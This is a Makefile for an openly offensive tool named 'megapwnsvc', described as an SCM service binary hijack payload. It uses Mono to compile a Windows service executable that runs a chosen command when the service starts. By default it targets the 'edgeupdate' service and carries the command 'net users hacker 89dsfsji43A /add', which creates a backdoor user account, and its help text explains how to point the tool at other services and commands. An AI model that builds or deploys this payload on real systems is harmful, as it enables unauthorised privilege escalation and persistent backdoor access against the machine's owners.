# ──────────────────────────────────────────────────────────────────────
#  Sharp SCM - Service Binary Hijack Payload
# ──────────────────────────────────────────────────────────────────────

NAME     := megapwnsvc

# Toolchain
MCS      := mcs

# Parameters (override from command line)
SVC      ?= edgeupdate
CMD      ?= net users hacker 89dsfsji43A /add

# Directories
SRCDIR   := src
DISTDIR  := dist

# Sources — generated config + all .cs in src/
GENFILE  := $(SRCDIR)/_Config.cs
CS_SRCS  := $(GENFILE) $(wildcard $(SRCDIR)/*.cs)

# References
MCS_REFS := -r:System.ServiceProcess.dll

# Output
ASSEMBLY := $(DISTDIR)/$(NAME).exe

# ──────────────────────────────────────────────────────────────────────
#  Targets
# ──────────────────────────────────────────────────────────────────────

.PHONY: all build clean help

all: build

# ── .NET Assembly (cross-compiled via Mono) ──────────────────────────

build: $(ASSEMBLY)

$(ASSEMBLY): $(GENFILE) $(wildcard $(SRCDIR)/*.cs) | $(DISTDIR)
	@echo "[*] Compiling service binary..."
	@echo "    SVC = $(SVC)"
	@echo "    CMD = $(CMD)"
	$(MCS) -sdk:4.8 $(CS_SRCS) $(MCS_REFS) -out:$@
	@echo "[+] $(ASSEMBLY)"

# ── Generate config with parameters ─────────────────────────────────

$(GENFILE): FORCE
	@printf 'static class Config\n{\n    public const string SVC_NAME = @"%s";\n    public const string SVC_CMD  = @"%s";\n}\n' '$(SVC)' '$(CMD)' > $@

FORCE:

# ── Directory creation ───────────────────────────────────────────────

$(DISTDIR):
	mkdir -p $(DISTDIR)

# ── Clean ────────────────────────────────────────────────────────────

clean:
	rm -rf $(DISTDIR) $(GENFILE)
	@echo "[*] Cleaned $(DISTDIR)/"

# ── Help ─────────────────────────────────────────────────────────────

help:
	@echo "$(NAME) - SCM Service Binary Hijack Payload"
	@echo ""
	@echo "  make build                 Compile service binary (default)"
	@echo "  make build SVC=wuauserv    Override service name"
	@echo "  make build CMD='whoami'    Override payload command"
	@echo "  make clean                 Remove all build artifacts"
	@echo "  make help                  Show this help"
	@echo ""
	@echo "Defaults:"
	@echo "  SVC = $(SVC)"
	@echo "  CMD = $(CMD)"
	@echo ""
	@echo "Artifacts go to $(DISTDIR)/"
	@echo ""
	@echo "Requirements:"
	@echo "  - mono-mcs    (apt install mono-mcs)"
